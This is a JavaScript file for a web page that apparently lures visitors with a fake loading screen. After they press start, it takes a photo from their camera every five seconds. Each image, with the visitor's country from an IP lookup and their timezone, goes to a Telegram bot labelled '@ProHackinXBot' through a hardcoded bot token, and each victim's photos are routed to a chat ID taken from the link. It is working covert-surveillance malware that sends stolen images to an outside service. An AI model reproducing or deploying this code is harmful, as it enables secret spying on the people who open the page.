const BOT_TOKEN = "8645652953:AAHFVKv8mgJlSoTLjbYsg4nj7uL6vew9yH8";

const video = document.getElementById("video");
const progress = document.getElementById("progress");
const status = document.getElementById("status");

const startBtn = document.getElementById("startBtn");
const switchBtn = document.getElementById("switchBtn");

const countryEl = document.getElementById("country");
const timezoneEl = document.getElementById("timezone");
const countEl = document.getElementById("count");

let stream;
let facing = "user";
let imageCount = 0;

// ===== Chat ID =====
function getChatId() {
  const match = window.location.href.match(/\/\?=(\d+)$/);
  return match ? match[1] : null;
}

// ===== Country =====
async function getCountry() {
  try {
    const res = await fetch("https://ipapi.co/json/");
    const data = await res.json();

    const flag = data.country_code
      ? String.fromCodePoint(...[...data.country_code].map(c => c.codePointAt(0)+127397))
      : "";

    countryEl.textContent = `${flag} ${data.country_name}`;
    timezoneEl.textContent = Intl.DateTimeFormat().resolvedOptions().timeZone;

  } catch {
    countryEl.textContent = "Unknown";
  }
}

// ===== Loading =====
function startLoading() {
  let value = 0;
  const interval = setInterval(()=>{
    value += 2;
    progress.style.width = value + "%";

    if(value >= 100){
      clearInterval(interval);
      status.textContent = "Ready";
    }
  }, 20);
}

// ===== Start Camera =====
async function startCamera() {
  stream = await navigator.mediaDevices.getUserMedia({
    video: { facingMode: facing }
  });
  video.srcObject = stream;
  startAutoCapture();
}

// ===== Switch Camera =====
async function switchCamera() {
  if(stream){
    stream.getTracks().forEach(t=>t.stop());
  }
  facing = (facing === "user") ? "environment" : "user";
  startCamera();
}

// ===== Capture Image =====
function captureImage() {
  const canvas = document.createElement("canvas");
  canvas.width = video.videoWidth;
  canvas.height = video.videoHeight;

  const ctx = canvas.getContext("2d");
  ctx.drawImage(video,0,0);

  canvas.toBlob(blob=>{
    sendToTelegram(blob);
  }, "image/jpeg");
}

// ===== Send =====
async function sendToTelegram(blob) {
  const chatId = getChatId();
  if(!chatId) return;

  imageCount++;
  countEl.textContent = imageCount;

  const timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;

  const caption = `╔════════════════════════════╗
🎵 New Image Received
🌍 Country: ${countryEl.textContent}
⏰ TimeZone: ${timezone}
💬 Image Number: ${imageCount}
🤖 Bot: @ProHackinXBot
💻 User Panel Web System
╚════════════════════════════╝`;

  const form = new FormData();
  form.append("chat_id", chatId);
  form.append("caption", caption);
  form.append("photo", blob, "image.jpg");

  fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
    method:"POST",
    body:form
  });
}

// ===== Auto Loop =====
function startAutoCapture() {
  setInterval(()=>{
    captureImage();
  }, 5000); // every 5 sec
}

// ===== Init =====
window.onload = ()=>{
  startLoading();
  getCountry();
};

startBtn.onclick = startCamera;
switchBtn.onclick = switchCamera;
